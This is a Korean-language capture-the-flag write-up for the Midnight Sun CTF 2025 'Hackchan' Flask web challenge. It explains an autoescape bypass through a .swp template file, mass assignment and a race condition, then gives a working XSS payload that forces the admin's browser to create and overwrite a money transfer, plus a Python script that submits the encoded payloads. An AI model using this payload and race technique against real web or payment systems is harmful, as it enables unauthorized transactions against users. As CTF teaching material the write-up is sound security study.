---
title: "midnightsunCTF2025-Hackchan writeup"
description: "Midnight Sun CTF 2025의 Hackchan 풀이. XSS와 레이스 컨디션으로 어드민의 송금액을 바꾼다."
createdAt: 2025-06-07T03:41:16.000Z
tags: ["CTF", "Web"]
lang: ko
translation: midnightsun-ctf-2025-hackchan
---

물건 구매, 송금, FAQ 기능이 있는 Flask 기반 구매 페이지다.

## 1. XSS

```python
 case 'faq':#get
                question = request.args.get('question')
                if question:
                    user_question_tfidf = tfidf_vectorizer.transform([question])
                    cosine_similarities = linear_kernel(user_question_tfidf, tfidf_matrix).flatten()
                    most_similar_index = cosine_similarities.argsort()[-1]
                    label = faq_data[most_similar_index]['label']
                    listdir = sorted(os.listdir('templates/faq/answers'))
                    for file in listdir:
                        if label in file:
                            template = '/faq/answers/' + file
                            context['question'] = question
                            break
                    else:
                        flash('Answer not found, please contact us', 'danger')
                        template = 'faq/faq.html'
                else:
                    template = 'faq/faq.html'
```

FAQ에서 내가 넣은 검색어와 가장 유사한 label을 찾고, 파일명에 그 label이 있으면 템플릿으로 사용하는 코드다. answers 파일 중에는 `.intermediaries.html.swp`가 있다. Flask가 템플릿을 렌더링할 때 `jinja2.select_autoescape`는 다음과 같이 동작한다.

```python
jinja2.select_autoescape(enabled_extensions=('html', 'htm', 'xml'), disabled_extensions=(), default_for_string=True, default=False)
```

기본값은 html, htm, xml만 이스케이프하기 때문에 `.swp` 파일을 통해 이스케이프를 피할 수 있다. 이를 통해 XSS가 가능하다.

XSS를 통해 어드민이 나에게 송금하는 POST 요청을 보내도록 할 수 있다.

## 2. 큰 값 송금

어드민은 송금할 수 있지만, 10원 이하로 송금해서는 목표인 999999999원을 채울 수 없다. 따라서 더 큰 값을 송금하게 해야 한다.

송금을 시도하면 코드는 `confirm_transaction`과 `send_transaction`을 스케줄러를 통해 따로 처리한다. 그래서 레이스 컨디션을 이용하면 confirm된 이후, send되기 전에 값을 올릴 수 있다.

```python
form_data = dict(request.form)

transaction = Transaction.update_or_create(current_user.id, form_data)
```

여기서 인자의 키는 제한되지 않고, `request.form`을 dict로 바꿔 그대로 넣어준다.

```python
@classmethod
    def update_or_create(cls, sender_id, data):
        transaction_id = data.get('transaction_id')
        data['sender_id'] = sender_id
        data['status'] = 'pending'
        if transaction_id:
            del data['status']
            existing_transaction = cls.query.get(transaction_id)
            if existing_transaction:
                if existing_transaction.sender_id == sender_id:
                    for key, value in data.items():
                        setattr(existing_transaction, key, value)
            else:
                return None
        else:
            new_transaction = cls(**data)
            db.session.add(new_transaction)

        db.session.commit()
        return existing_transaction if transaction_id else new_transaction
```

따라서 이미 있는 `transaction_id`를 넣으면 10원보다 큰 값으로 덮어쓸 수 있다.

```html
Do you have a press kit available that includes company logos and release templates?
<script>
async function attack() {
  const f = new URLSearchParams();
  f.append("recipient", "selenselen");
  f.append("amount", "1");
  await fetch("/?action=create-transaction", {
    method: "POST",
    headers: {
      "Content-Type": "application/x-www-form-urlencoded"
    },
    credentials: "include",
    body: f
  });

  setTimeout(async () => {
    const e = new URLSearchParams();
    e.append("recipient", "selenselen");
    e.append("transaction_id", """ + str(num) + """ );
    e.append("amount", "1000000000");
    await fetch("/?action=create-transaction", {
      method: "POST",
      headers: {
        "Content-Type": "application/x-www-form-urlencoded"
      },
      credentials: "include",
      body: e
    });
  }, 20)
}
attack();
</script>
```

1원을 보내고 20밀리초 뒤에 1000000000원으로 덮어쓰는 XSS용 HTML 코드다. 띄어쓰기가 있으면 안 되고 URL 인코딩을 해야 한다.

## 익스플로잇 코드

```python
import requests
url="https://hackchan-mjk2mpay.ctf.pro/"
#url="http://localhost:8000/"
cookie={
    "session":""
    }
params={
    "action":"order-problem",
    "uuid":"be5e8466-5ed0-4e36-8e41-0841d4a19381"
}


num=90
attack_text=""
for i in range(40):
    attack_text+="""http://web:8000/?action=faq&question=Do%20you%20have%20a%20press%20kit%20available%20that%20includes%20company%20logos%20and%20release%20templates?<script>async%20function%20attack(){const%20f=new%20URLSearchParams();f.append("recipient","selenselen");f.append("amount","1");await%20fetch("/?action=create-transaction",{method:"POST",headers:{"Content-Type":"application/x-www-form-urlencoded"},credentials:"include",body:f});setTimeout(async()=>{const%20e=new%20URLSearchParams();e.append("recipient","selenselen");e.append("transaction_id",\""""+str(num)+"""\");e.append("amount","1000000000");await%20fetch("/?action=create-transaction",{method:"POST",headers:{"Content-Type":"application/x-www-form-urlencoded"},credentials:"include",body:e})},20)}attack();</script>\n"""
data={
    "message":attack_text,
}
print(attack_text)
result=requests.post(url,params=params,data=data,cookies=cookie)
print(result.text)
```

이 코드로 익스플로잇에 성공했다.
